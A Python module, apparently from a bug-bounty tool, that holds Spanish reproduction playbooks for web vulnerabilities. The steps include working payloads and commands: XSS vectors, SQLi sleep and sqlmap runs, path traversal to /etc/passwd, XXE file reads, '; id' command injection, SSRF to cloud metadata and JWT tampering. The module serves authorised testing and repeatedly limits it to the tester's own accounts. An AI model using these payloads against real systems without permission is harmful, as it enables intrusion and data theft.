"""Per-vulnerability reproduction playbooks ("masticado" step-by-step).

Each playbook is a list of atomic steps (title/detail/command/screenshot) that
walk a hunter through recreating a specific vulnerability class with Burp Suite,
exact clicks and exact commands. They serve two purposes:

1. Deterministic guides (no LLM): the matched playbook is injected as the
   exploitation steps, so the guide is detailed even offline.
2. LLM guides: the matched playbook is handed to the model as a concrete
   reference it must expand and adapt to the real finding (never shrink).

Placeholders {asset} (full URL/base) and {host} (hostname) are filled in when a
playbook is instantiated for a concrete finding.
"""
from __future__ import annotations

# Order matters: the first category whose keywords match the finding wins.
CATEGORY_KEYWORDS = [
    ("idor", ("idor", "bola", "insecure direct object", "object reference", "broken object level")),
    ("bfla", ("bfla", "function level", "broken function", "privilege escalation", "escalada de privilegios", "admin endpoint")),
    ("ssrf", ("ssrf", "server side request", "server-side request")),
    ("sqli", ("sqli", "sql injection", "inyección sql", "inyeccion sql")),
    ("xss", ("xss", "cross site scripting", "cross-site scripting")),
    ("open_redirect", ("open redirect", "redirección abierta", "redireccion abierta")),
    ("ssti", ("ssti", "template injection", "plantilla")),
    ("lfi", ("lfi", "path traversal", "directory traversal", "file inclusion", "traversal")),
    ("xxe", ("xxe", "xml external", "entidad externa")),
    ("auth", ("jwt", "token", "session", "sesión", "sesion", "2fa", "mfa", "login", "authentication", "autenticación", "autenticacion", "reset", "oauth")),
    ("csrf", ("csrf", "cross site request forgery", "cross-site request forgery")),
    ("upload", ("file upload", "subida de archivo", "unrestricted upload", "arbitrary file")),
    ("rce", ("rce", "remote code", "command injection", "ejecución de código", "ejecucion de codigo", "inyección de comandos", "inyeccion de comandos")),
    ("cors", ("cors", "cross-origin resource sharing")),
    ("race", ("race condition", "condición de carrera", "condicion de carrera")),
    ("takeover", ("subdomain takeover", "takeover", "cname colgante", "dangling")),
    ("secrets", ("secret", "secreto", "api key", "api_key", "credential", "credencial", "hardcoded", "token filtrado")),
]


def detect_category(finding: dict) -> str | None:
    blob = f"{finding.get('title') or ''} {finding.get('vuln_type') or ''} {finding.get('description') or ''}".lower()
    for cat, kws in CATEGORY_KEYWORDS:
        if any(k in blob for k in kws):
            return cat
    return None


# --- building blocks ------------------------------------------------------

def _repeater(detail_extra: str = "") -> str:
    return (
        "1) En Burp ve a Proxy > HTTP history y localiza la petición objetivo (usa el filtro por "
        "host/URL de la barra superior si hay mucho ruido).\n"
        "2) Haz clic derecho sobre ella > «Send to Repeater» (o Ctrl+R). Cambia a la pestaña "
        "Repeater (arriba).\n"
        + detail_extra
    )


# --- playbooks ------------------------------------------------------------

PLAYBOOKS: dict[str, list[dict]] = {
    "idor": [
        {
            "title": "Capturar una petición propia que referencia un objeto por ID",
            "detail": (
                "1) Con la sesión de la Cuenta A (atacante) y Burp interceptando, abre un recurso "
                "TUYO (una factura, un perfil, un mensaje, un pedido…).\n"
                "2) En Proxy > HTTP history localiza la petición que trae ese objeto (verás algo "
                "como GET /api/orders/1001 o ?id=1001).\n"
                "3) Anota el patrón del identificador (numérico secuencial, UUID, hash) y el valor "
                "exacto de TU objeto (Cuenta A)."
            ),
            "command": "curl -sk '{asset}' -H 'Authorization: Bearer <TOKEN_DE_A>'",
            "screenshot": "Captura de Proxy > HTTP history con tu petición seleccionada y, en el panel inferior, la URL con tu ID de objeto (Cuenta A) y la respuesta 200 con tus datos.",
        },
        {
            "title": "Obtener el ID del objeto de la Cuenta B (víctima)",
            "detail": (
                "1) Cambia al perfil/navegador de la Cuenta B (víctima) e inicia sesión.\n"
                "2) Crea o abre un recurso propio de B equivalente al de A y anota su ID (p. ej. "
                "1002). No uses datos de terceros reales: solo tus dos cuentas de prueba.\n"
                "3) Vuelve al perfil de la Cuenta A sin cerrar la sesión de B."
            ),
            "command": "",
            "screenshot": "Captura del perfil de la Cuenta B mostrando su objeto y el ID (p. ej. 1002), para probar luego que A accede a algo que es de B.",
        },
        {
            "title": "Reemplazar el ID en Repeater con la sesión de A",
            "detail": _repeater(
                "3) En la petición, sustituye TU ID (de A) por el ID del objeto de la Cuenta B "
                "(deja intactas tus cookies/Authorization de la Cuenta A).\n"
                "4) Pulsa «Send» (Ctrl+Enter) y observa el panel Response: Status code, Length y "
                "el cuerpo.\n"
                "5) Si devuelve 200 con los datos de la Cuenta B, es un IDOR confirmado: estás "
                "leyendo datos de otra cuenta usando TU sesión."
            ),
            "command": "curl -sk '{asset_b}' -H 'Authorization: Bearer <TOKEN_DE_A>'",
            "screenshot": "Captura de Repeater con la petición enviada por la Cuenta A pidiendo el ID de la Cuenta B, mostrando Status 200 y en la respuesta datos que pertenecen a B (tu marca de prueba). Resalta el ID y el dato que confirma el acceso cruzado.",
        },
        {
            "title": "Comprobar escritura y IDs vecinos (ampliar impacto)",
            "detail": (
                "1) Si la lectura funciona, prueba también métodos de escritura sobre el objeto de "
                "B: cambia el método a PUT/PATCH/DELETE en Repeater (clic en el verbo) y envía un "
                "cambio inocuo.\n"
                "2) Para demostrar alcance, selecciona el ID y envíalo a Intruder (Ctrl+I): ataque "
                "Sniper, payload de números (p. ej. 1000–1010), Start attack y ordena por Length/"
                "Status para ver cuántos objetos ajenos respondes.\n"
                "3) NO extraigas datos masivos de usuarios reales: con 1–2 IDs propios basta para "
                "demostrarlo; parar ahí es parte del alcance responsable."
            ),
            "command": "curl -sk -X PUT '{asset_b}' -H 'Authorization: Bearer <TOKEN_DE_A>' -H 'Content-Type: application/json' -d '{\"note\":\"poc-idor\"}'",
            "screenshot": "Captura de Repeater (o del resultado de Intruder) mostrando que A puede modificar o enumerar objetos de B. Incluye el verbo HTTP y el Status.",
        },
    ],
    "ssrf": [
        {
            "title": "Preparar un punto de escucha fuera de banda (OOB)",
            "detail": (
                "1) Abre Burp > pestaña Collaborator (Pro) y pulsa «Copy to clipboard» para copiar "
                "un subdominio único (algo.oastify.com). Sin Pro, usa interactsh-client "
                "(proyecto ProjectDiscovery) o un webhook/servidor propio que controles.\n"
                "2) Ese dominio será tu «canario»: si el servidor del objetivo lo visita, tendrás "
                "prueba de SSRF."
            ),
            "command": "interactsh-client",
            "screenshot": "Captura de Burp Collaborator (o de interactsh-client en la terminal) con el subdominio único que vas a usar como canario.",
        },
        {
            "title": "Inyectar tu canario en el parámetro que acepta una URL",
            "detail": _repeater(
                "3) Localiza el parámetro que recibe una URL (avatar por URL, webhook, import, "
                "render de PDF, «fetch», preview de enlaces…).\n"
                "4) Sustituye su valor por tu dominio Collaborator/interactsh (p. ej. "
                "http://<TU-ID>.oastify.com) y pulsa Send.\n"
                "5) Revisa Collaborator > «Poll now» (o la consola de interactsh): si aparece una "
                "interacción DNS/HTTP desde la IP del objetivo, el servidor hizo la petición por ti."
            ),
            "command": "curl -sk -X POST '{asset}' -H 'Content-Type: application/json' -d '{\"url\":\"http://<TU-ID>.oastify.com\"}'",
            "screenshot": "Captura de Burp Collaborator con la interacción DNS/HTTP recibida (fecha, tipo e IP de origen) junto a la petición que la provocó en Repeater.",
        },
        {
            "title": "Intentar escalar a metadata de la nube / servicios internos",
            "detail": (
                "1) Solo si el programa lo permite y sin extraer secretos reales más allá de la "
                "prueba mínima: apunta el parámetro a direcciones internas típicas.\n"
                "2) AWS: http://169.254.169.254/latest/meta-data/ ; GCP/Azure con su cabecera "
                "correspondiente. Prueba también http://127.0.0.1:<puerto> y http://localhost.\n"
                "3) Si la respuesta refleja contenido interno (o cambia Status/Length frente a un "
                "dominio externo), documenta la diferencia SIN volcar credenciales completas."
            ),
            "command": "curl -sk -X POST '{asset}' -H 'Content-Type: application/json' -d '{\"url\":\"http://169.254.169.254/latest/meta-data/\"}'",
            "screenshot": "Captura de Repeater mostrando la respuesta del objetivo al apuntar a un recurso interno (metadata/localhost), con la diferencia de Status/Length respecto a un dominio externo. Oculta cualquier credencial.",
        },
    ],
    "xss": [
        {
            "title": "Localizar el punto de inyección reflejado/almacenado",
            "detail": (
                "1) Con Burp activo, navega hasta el campo o parámetro sospechoso e introduce una "
                "marca única inofensiva, p. ej. bbaixss123.\n"
                "2) En Proxy > HTTP history busca esa marca en la respuesta (clic en la petición > "
                "pestaña Response > Ctrl+F > bbaixss123) y fíjate en el CONTEXTO donde aparece: "
                "¿dentro de HTML, de un atributo, de <script>, de un href?"
            ),
            "command": "curl -sk '{asset}' | grep -n 'bbaixss123'",
            "screenshot": "Captura de la respuesta en Burp con tu marca única reflejada, resaltando el contexto (HTML/atributo/script) donde aparece.",
        },
        {
            "title": "Construir el payload según el contexto y enviarlo por Repeater",
            "detail": _repeater(
                "3) Elige el payload según el contexto: en HTML <script>alert(document.domain)"
                "</script>; en atributo \"><img src=x onerror=alert(document.domain)>; en JS "
                "';alert(document.domain);//.\n"
                "4) Coloca el payload en el parámetro, pulsa Send y comprueba en Response que sale "
                "sin escapar (sin convertir < en &lt;)."
            ),
            "command": "curl -sk -G '{asset}' --data-urlencode 'q=<img src=x onerror=alert(document.domain)>'",
            "screenshot": "Captura de Repeater con el payload en la petición y, en la respuesta, el payload devuelto SIN escapar (los < siguen siendo <).",
        },
        {
            "title": "Probar la ejecución real en el navegador",
            "detail": (
                "1) Copia la URL final (con el payload) o reproduce el envío del formulario en el "
                "navegador con el proxy activo.\n"
                "2) Debe aparecer el alert con el dominio del objetivo (document.domain), lo que "
                "prueba ejecución en su origen. Para XSS almacenado, recarga la página como otro "
                "usuario de prueba y confirma que también salta ahí.\n"
                "3) Usa alert(document.domain) (no payloads dañinos ni robo de cookies reales); "
                "con demostrar la ejecución basta."
            ),
            "command": "",
            "screenshot": "Captura del navegador con el alert(document.domain) visible y la barra de direcciones mostrando el dominio del objetivo y la URL con el payload.",
        },
    ],
    "sqli": [
        {
            "title": "Detectar la inyección con una prueba lógica (sin volcar datos)",
            "detail": _repeater(
                "3) En el parámetro sospechoso envía primero una comilla ' y observa si cambia el "
                "Status/Length o aparece un error SQL.\n"
                "4) Confirma con un par booleano: valor AND 1=1 (verdadero) frente a valor AND 1=2 "
                "(falso). Si las respuestas difieren de forma consistente, hay SQLi.\n"
                "5) Para inyección ciega por tiempo, prueba una carga que duerma el servidor y "
                "compara el tiempo de respuesta (columna Time en Repeater)."
            ),
            "command": "curl -sk -G '{asset}' --data-urlencode \"id=1' AND SLEEP(5)-- -\" -w '\\nTiempo: %{time_total}s\\n'",
            "screenshot": "Captura de Repeater mostrando la diferencia entre 1=1 y 1=2 (o el retardo de la inyección por tiempo), con Status/Length/Time visibles.",
        },
        {
            "title": "Confirmar de forma controlada con sqlmap",
            "detail": (
                "1) Guarda la petición vulnerable desde Burp: clic derecho > «Copy to file» o "
                "«Save item» para obtener un fichero request.txt.\n"
                "2) Lanza sqlmap sobre ese request marcando el parámetro, con nivel bajo para no "
                "saturar. Limítate a demostrar (banner, usuario, BD actual); NO vuelques tablas de "
                "usuarios reales.\n"
                "3) Guarda la salida que confirme el DBMS y la inyección como evidencia."
            ),
            "command": "sqlmap -r request.txt -p id --batch --banner --current-user --current-db --level 1 --risk 1",
            "screenshot": "Captura de la terminal con sqlmap confirmando el parámetro inyectable y el DBMS/usuario/BD actual (sin datos de clientes reales).",
        },
    ],
    "open_redirect": [
        {
            "title": "Identificar el parámetro de redirección",
            "detail": _repeater(
                "3) Busca parámetros tipo next, url, redirect, returnTo, dest, continue, callback.\n"
                "4) Cambia su valor por tu dominio (https://example.net) y envía la petición.\n"
                "5) Mira la respuesta: un 30x con Location: https://example.net (o un meta/JS "
                "redirect hacia ahí) confirma el open redirect."
            ),
            "command": "curl -sk -i '{asset}' | grep -i '^location:'",
            "screenshot": "Captura de Repeater con el parámetro apuntando a tu dominio y la cabecera Location de la respuesta redirigiendo fuera del sitio.",
        },
        {
            "title": "Probar bypasses y valorar el encadenado",
            "detail": (
                "1) Si filtran dominios, prueba variantes: //example.net, https:example.net, "
                "https://objetivo.com@example.net, /\\example.net, o un subdominio que controles.\n"
                "2) Un open redirect suele ser low por sí solo; su valor sube si lo encadenas con "
                "OAuth (robo de code en redirect_uri) o con un SSRF. Documenta el encadenado si "
                "aplica para justificar mayor severidad."
            ),
            "command": "",
            "screenshot": "Captura del navegador siguiendo la redirección hasta tu dominio externo, con la URL de origen (del objetivo) y el destino visibles.",
        },
    ],
    "ssti": [
        {
            "title": "Detectar la plantilla con una operación matemática",
            "detail": _repeater(
                "3) En el campo reflejado envía {{7*7}} y ${7*7} y #{7*7}.\n"
                "4) Si en la respuesta aparece 49, el valor se evalúa en el servidor: hay SSTI. El "
                "payload que funcione indica el motor (Jinja2, Twig, Freemarker, Velocity…)."
            ),
            "command": "curl -sk -G '{asset}' --data-urlencode 'name={{7*7}}'",
            "screenshot": "Captura de Repeater con {{7*7}} en la petición y 49 en la respuesta, probando la evaluación en servidor.",
        },
        {
            "title": "Demostrar impacto de forma mínima",
            "detail": (
                "1) Según el motor, usa un payload de PoC que liste la config o el usuario actual, "
                "sin ejecutar comandos destructivos (p. ej. en Jinja2 leer una variable de "
                "configuración).\n"
                "2) Si demuestras lectura de datos del servidor o RCE, documenta solo lo mínimo "
                "(id del usuario del proceso) y detente; no toques el sistema de ficheros real."
            ),
            "command": "",
            "screenshot": "Captura de Repeater con el PoC del motor de plantillas devolviendo información del servidor (p. ej. el usuario del proceso), suficiente para demostrar el impacto.",
        },
    ],
    "lfi": [
        {
            "title": "Probar secuencias de traversal en el parámetro de fichero",
            "detail": _repeater(
                "3) En el parámetro que referencia un fichero (file, path, doc, template, page) "
                "envía ../../../../etc/passwd y, en Windows, ..\\..\\..\\windows\\win.ini.\n"
                "4) Si la respuesta muestra el contenido del fichero (root:x:0:0 en Linux), es LFI/"
                "path traversal.\n"
                "5) Si filtran ../, prueba codificaciones: %2e%2e%2f, doble URL-encode %252e%252e"
                "%252f, o ....// (bypass por filtrado simple)."
            ),
            "command": "curl -sk -G '{asset}' --data-urlencode 'file=../../../../etc/passwd'",
            "screenshot": "Captura de Repeater con la secuencia de traversal en la petición y el contenido de /etc/passwd (o win.ini) en la respuesta.",
        },
    ],
    "xxe": [
        {
            "title": "Enviar un XML con una entidad externa",
            "detail": _repeater(
                "3) Cambia el Content-Type a application/xml (o localiza un endpoint que ya reciba "
                "XML, SOAP o SAML).\n"
                "4) Envía un cuerpo con una entidad que lea un fichero local; comprueba si su "
                "contenido se refleja en la respuesta. Para XXE ciego, apunta la entidad a tu "
                "Collaborator/interactsh y revisa la interacción OOB."
            ),
            "command": "curl -sk -X POST '{asset}' -H 'Content-Type: application/xml' --data '<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/hostname\">]><r>&x;</r>'",
            "screenshot": "Captura de Repeater con el payload XXE en la petición y, en la respuesta, el contenido del fichero local (o la interacción OOB en Collaborator para el caso ciego).",
        },
    ],
    "auth": [
        {
            "title": "Capturar y decodificar el token/sesión",
            "detail": (
                "1) Inicia sesión con la Cuenta A y, en Proxy > HTTP history, localiza la cabecera "
                "Authorization o la cookie de sesión.\n"
                "2) Si es un JWT (tres bloques separados por puntos), pégalo en Burp Decoder o en "
                "jwt.io para ver header y payload: fíjate en alg, exp y los claims de rol/usuario."
            ),
            "command": "jwt_tool <TOKEN>",
            "screenshot": "Captura del JWT decodificado mostrando alg, exp y los claims (rol, id de usuario). Tapa el token completo.",
        },
        {
            "title": "Probar la manipulación (alg=none, firma, caducidad, rol)",
            "detail": _repeater(
                "3) Prueba vectores según el caso: alg=none y firma vacía; cambiar un claim de rol "
                "(user→admin) y reenviar; reutilizar un token tras el logout; aceptar un token "
                "caducado.\n"
                "4) Envía cada variante a un endpoint protegido y compara Status/contenido: si una "
                "variante manipulada sigue autenticada o escala privilegios, es reportable."
            ),
            "command": "jwt_tool <TOKEN> -X a -I -pc role -pv admin",
            "screenshot": "Captura de Repeater enviando el token manipulado a un endpoint protegido y recibiendo 200 con privilegios o datos que no deberías tener.",
        },
        {
            "title": "Verificar el fallo con dos cuentas / sesión limpia",
            "detail": (
                "1) Confirma el impacto repitiendo desde una sesión limpia (otro perfil) para "
                "descartar un estado previo.\n"
                "2) Si es account takeover vía reset/OAuth, documenta la cadena completa (petición "
                "de reset con Host/X-Forwarded-Host hacia tu dominio, token recibido, uso del "
                "token) usando solo tus cuentas de prueba A y B."
            ),
            "command": "",
            "screenshot": "Captura que demuestra el acceso no autorizado reproducido desde una sesión limpia (perfil distinto), con la marca de tus cuentas de prueba.",
        },
    ],
    "csrf": [
        {
            "title": "Confirmar que la acción no exige token anti-CSRF válido",
            "detail": _repeater(
                "3) Localiza una acción sensible que cambie estado (cambiar email, transferir, "
                "borrar).\n"
                "4) En Repeater, elimina la cabecera/parámetro CSRF-token (o ponle un valor "
                "inválido) manteniendo la cookie de sesión, y reenvía. Si la acción se ejecuta "
                "(200 y el cambio se aplica), no hay protección CSRF efectiva.\n"
                "5) Comprueba también si acepta la petición sin cabeceras tipo Origin/Referer."
            ),
            "command": "curl -sk -X POST '{asset}' -H 'Cookie: session=<COOKIE_DE_A>' -d 'email=atacante@test.com'",
            "screenshot": "Captura de Repeater con la petición sin token CSRF (o inválido) devolviendo 200 y aplicando el cambio con solo la cookie de sesión.",
        },
        {
            "title": "Generar y probar el PoC HTML",
            "detail": (
                "1) En Burp (Pro) usa clic derecho > Engagement tools > Generate CSRF PoC; sin Pro, "
                "escribe un <form> HTML que envíe la misma petición con autosubmit.\n"
                "2) Abre el PoC en el navegador con la sesión de la víctima (Cuenta B) activa y "
                "comprueba que la acción se ejecuta sin su consentimiento.\n"
                "3) Guarda el HTML del PoC: tendrás que adjuntarlo al reporte."
            ),
            "command": "",
            "screenshot": "Captura del PoC HTML ejecutándose en el navegador de la Cuenta B y el resultado (el cambio aplicado en la cuenta de B).",
        },
    ],
    "upload": [
        {
            "title": "Subir un fichero de prueba y observar cómo se guarda",
            "detail": (
                "1) Con Burp activo, sube una imagen legítima y localiza la petición POST de subida "
                "en HTTP history.\n"
                "2) Anota la URL donde queda accesible el fichero y el nombre/ruta resultante "
                "(¿respeta tu nombre?, ¿es pública?, ¿secuencial?)."
            ),
            "command": "",
            "screenshot": "Captura de la petición de subida en Burp y de la URL pública donde queda el fichero.",
        },
        {
            "title": "Intentar el bypass con un PoC inocuo en Repeater",
            "detail": _repeater(
                "3) Envía la subida a Repeater y manipula el nombre/Content-Type: doble extensión "
                "(poc.php.jpg), extensiones alternativas (.phtml, .phar), Content-Type image/jpeg "
                "con cuerpo de script, o SVG con onload.\n"
                "4) Usa SIEMPRE un PoC inofensivo (p. ej. <?php echo 123; ?> o un SVG con "
                "alert(document.domain)); nunca una webshell real.\n"
                "5) Accede a la URL resultante: si el servidor ejecuta/renderiza tu contenido, hay "
                "subida insegura."
            ),
            "command": "curl -sk -X POST '{asset}' -F 'file=@poc.php.jpg;type=image/jpeg'",
            "screenshot": "Captura de Repeater con el fichero manipulado aceptado y del navegador/terminal accediendo a la URL donde el PoC inocuo se ejecuta o renderiza.",
        },
    ],
    "rce": [
        {
            "title": "Inyectar un separador de comandos controlado",
            "detail": _repeater(
                "3) En el parámetro sospechoso añade separadores con un comando inofensivo y de "
                "efecto medible: ; id, | id, `id`, $(id), o un ping a tu Collaborator.\n"
                "4) Si la respuesta incluye la salida de id (uid=…) o recibes la interacción OOB, "
                "hay inyección de comandos. Para ciega, usa el retardo (sleep) o el canario OOB."
            ),
            "command": "curl -sk -G '{asset}' --data-urlencode 'host=127.0.0.1; id'",
            "screenshot": "Captura de Repeater con la salida de `id` (uid=/gid=) en la respuesta, o la interacción recibida en Collaborator para el caso ciego.",
        },
        {
            "title": "Demostrar el alcance sin dañar el sistema",
            "detail": (
                "1) Con demostrar la ejecución (id, hostname, whoami) es suficiente para el "
                "reporte; no descargues herramientas, no abras reverse shells persistentes ni "
                "toques ficheros del sistema.\n"
                "2) Documenta el comando, su salida y la marca de tiempo."
            ),
            "command": "",
            "screenshot": "Captura con la salida de un segundo comando inocuo (p. ej. hostname) confirmando ejecución estable, con marca de tiempo.",
        },
    ],
    "cors": [
        {
            "title": "Comprobar el reflejo del Origin con credenciales",
            "detail": _repeater(
                "3) Añade a la petición una cabecera Origin: https://evil.example y reenvía.\n"
                "4) En la respuesta mira Access-Control-Allow-Origin y Access-Control-Allow-"
                "Credentials. Si refleja tu Origin arbitrario Y Allow-Credentials es true, "
                "cualquier web puede leer datos autenticados de la víctima.\n"
                "5) Prueba también Origin: null y subdominios de confianza."
            ),
            "command": "curl -sk -i '{asset}' -H 'Origin: https://evil.example' | grep -i '^access-control'",
            "screenshot": "Captura de Repeater con Origin: https://evil.example en la petición y, en la respuesta, Access-Control-Allow-Origin reflejándolo junto a Allow-Credentials: true.",
        },
        {
            "title": "PoC de robo de datos desde un origen externo",
            "detail": (
                "1) Monta una página sencilla que haga fetch('{asset}', {credentials:'include'}) y "
                "muestre la respuesta.\n"
                "2) Ábrela con la sesión de la Cuenta B activa: si lees sus datos desde tu origen, "
                "el impacto está demostrado. Usa solo tu cuenta de prueba."
            ),
            "command": "",
            "screenshot": "Captura del navegador en tu origen externo mostrando datos autenticados de la cuenta de prueba obtenidos vía CORS.",
        },
    ],
    "race": [
        {
            "title": "Preparar la petición de una acción de un solo uso",
            "detail": (
                "1) Identifica una acción que debería ocurrir una sola vez (canjear cupón/saldo, "
                "aceptar invitación, retirar, votar).\n"
                "2) Captúrala en Burp y envíala a Repeater. En Burp Pro, agrúpala en una pestaña de "
                "grupo para el envío en paralelo (single-packet attack)."
            ),
            "command": "",
            "screenshot": "Captura de la petición de la acción de un solo uso en Repeater, lista para lanzarse en paralelo.",
        },
        {
            "title": "Lanzar múltiples peticiones en paralelo y contar el efecto",
            "detail": (
                "1) En Burp Pro: en el grupo de pestañas, «Send group in parallel (single-packet "
                "attack)». Sin Pro, usa el comando de abajo para disparar ~20 peticiones a la vez.\n"
                "2) Comprueba el estado final: si el cupón/saldo se aplicó más veces de las "
                "permitidas, es una race condition con impacto económico.\n"
                "3) Usa importes mínimos y tu propia cuenta; revierte el efecto si el programa lo "
                "permite."
            ),
            "command": "seq 1 20 | xargs -P 20 -I_ curl -sk -o /dev/null -w '%{http_code}\\n' -X POST '{asset}' -H 'Authorization: Bearer <TOKEN>' -d 'code=CUPONUNICO'",
            "screenshot": "Captura mostrando el conteo final (p. ej. el saldo/cupón aplicado N veces) que demuestra que la acción de un solo uso se ejecutó varias veces.",
        },
    ],
    "takeover": [
        {
            "title": "Verificar el CNAME colgante",
            "detail": (
                "1) Resuelve el CNAME del subdominio y comprueba a qué servicio externo apunta "
                "(GitHub Pages, Heroku, S3, Azure, Fastly…).\n"
                "2) Visita el subdominio: un error del proveedor tipo «NoSuchBucket», «There isn't "
                "a GitHub Pages site here» o «no such app» indica que el recurso está libre."
            ),
            "command": "dig CNAME {host} +short && curl -sk -i https://{host}",
            "screenshot": "Captura con la salida de dig mostrando el CNAME al proveedor externo y la respuesta del subdominio con el mensaje de recurso inexistente.",
        },
        {
            "title": "Reclamar el recurso con una prueba inofensiva",
            "detail": (
                "1) Da de alta en el proveedor el recurso que el CNAME espera (el nombre del bucket "
                "/app/página) usando tu cuenta.\n"
                "2) Publica una página de PoC claramente identificada (p. ej. un texto «PoC "
                "takeover por <tu alias> para <programa>»), sin contenido malicioso.\n"
                "3) Vuelve a cargar el subdominio del objetivo: si muestra TU contenido, el takeover "
                "está probado. Libera el recurso tras documentarlo."
            ),
            "command": "",
            "screenshot": "Captura del subdominio del objetivo sirviendo tu página de PoC identificada, con la URL del objetivo en la barra de direcciones.",
        },
    ],
    "secrets": [
        {
            "title": "Localizar el secreto exacto y su origen",
            "detail": (
                "1) Vuelve al fichero/respuesta donde apareció (bundle JS, .env, respuesta de API, "
                "commit) y abre el recurso completo.\n"
                "2) Copia el patrón del secreto y su contexto (nombre de variable, servicio al que "
                "pertenece). Anota desde cuándo está expuesto (mira versiones antiguas en Wayback "
                "si es web)."
            ),
            "command": "curl -sk '{asset}' | grep -niE '(api[_-]?key|secret|token|authorization|AKIA[0-9A-Z]{16})'",
            "screenshot": "Captura del fichero/respuesta con el secreto localizado y su contexto (nombre de variable/servicio). Tapa parcialmente el valor del secreto.",
        },
        {
            "title": "Validar que el secreto es real con la llamada mínima",
            "detail": (
                "1) Comprueba su validez con la petición de menor impacto posible (un «quién soy» "
                "de la API, listar sólo tu propio recurso).\n"
                "2) NO exfiltres datos ni uses el secreto para acceder a información de terceros: "
                "con probar que autentica basta.\n"
                "3) Documenta qué permisos otorga para justificar la severidad (lectura, escritura, "
                "admin)."
            ),
            "command": "",
            "screenshot": "Captura de la respuesta que confirma que el secreto es válido (p. ej. un endpoint de identidad devolviendo 200), sin volcar datos sensibles.",
        },
    ],
    "bfla": [
        {
            "title": "Descubrir el endpoint privilegiado",
            "detail": (
                "1) Encuentra rutas de administración o de otra función (en el JS, en la "
                "documentación, en /api/admin/*, en respuestas de la propia app).\n"
                "2) Con la Cuenta A (usuario sin privilegios) y Burp, observa qué endpoints usa el "
                "rol alto si tienes acceso a uno, o deduce la ruta por convención."
            ),
            "command": "curl -sk '{asset}' -H 'Authorization: Bearer <TOKEN-USUARIO-NORMAL>'",
            "screenshot": "Captura del origen del endpoint privilegiado (JS/doc/respuesta) que un usuario normal no debería poder invocar.",
        },
        {
            "title": "Invocar la función privilegiada con un usuario normal",
            "detail": _repeater(
                "3) Toma una petición de un endpoint privilegiado y reemplaza el token/cookie por "
                "el de la Cuenta A (sin privilegios), manteniendo el resto igual.\n"
                "4) Envía: si responde 200 y ejecuta la acción de administración, la autorización "
                "se controla solo en la UI y no en el servidor (BFLA)."
            ),
            "command": "curl -sk -X POST '{asset}' -H 'Authorization: Bearer <TOKEN-USUARIO-NORMAL>' -H 'Content-Type: application/json' -d '{}'",
            "screenshot": "Captura de Repeater con el endpoint de administración ejecutado usando el token de un usuario normal (Status 200 y la acción aplicada).",
        },
    ],
}


def instantiate(category: str, finding: dict) -> list[dict]:
    """Return the playbook steps for a category, with {asset}/{host}/{asset_b} filled in."""
    from . import scope  # local import to avoid cycles

    steps = PLAYBOOKS.get(category)
    if not steps:
        return []
    asset = str(finding.get("asset") or "").strip() or "{el activo afectado}"
    host = scope.host_of(asset) or asset
    # A sibling asset where the object id is swapped for the victim's (best-effort).
    asset_b = asset
    import re
    m = re.search(r"(\d+)(?!.*\d)", asset)
    if m:
        try:
            asset_b = asset[:m.start()] + str(int(m.group(1)) + 1) + asset[m.end():]
        except ValueError:
            asset_b = asset

    def fill(text: str) -> str:
        return (text or "").replace("{asset_b}", asset_b).replace("{asset}", asset).replace("{host}", host)

    out = []
    for st in steps:
        out.append({
            "title": st["title"],
            "detail": fill(st.get("detail", "")),
            "command": fill(st.get("command", "")),
            "screenshot": fill(st.get("screenshot", "")),
        })
    return out


def reference_text(category: str, finding: dict) -> str:
    """Compact playbook text handed to the LLM as a reference to expand (not shrink)."""
    steps = instantiate(category, finding)
    if not steps:
        return ""
    lines = [f"PLAYBOOK DE REFERENCIA ({category}) — amplíalo y adáptalo al hallazgo real, "
             "sin reducir el nivel de detalle ni omitir pasos de Burp/cuentas:"]
    for i, st in enumerate(steps, 1):
        lines.append(f"{i}. {st['title']}\n{st['detail']}")
        if st.get("command"):
            lines.append(f"   comando: {st['command']}")
    return "\n".join(lines)
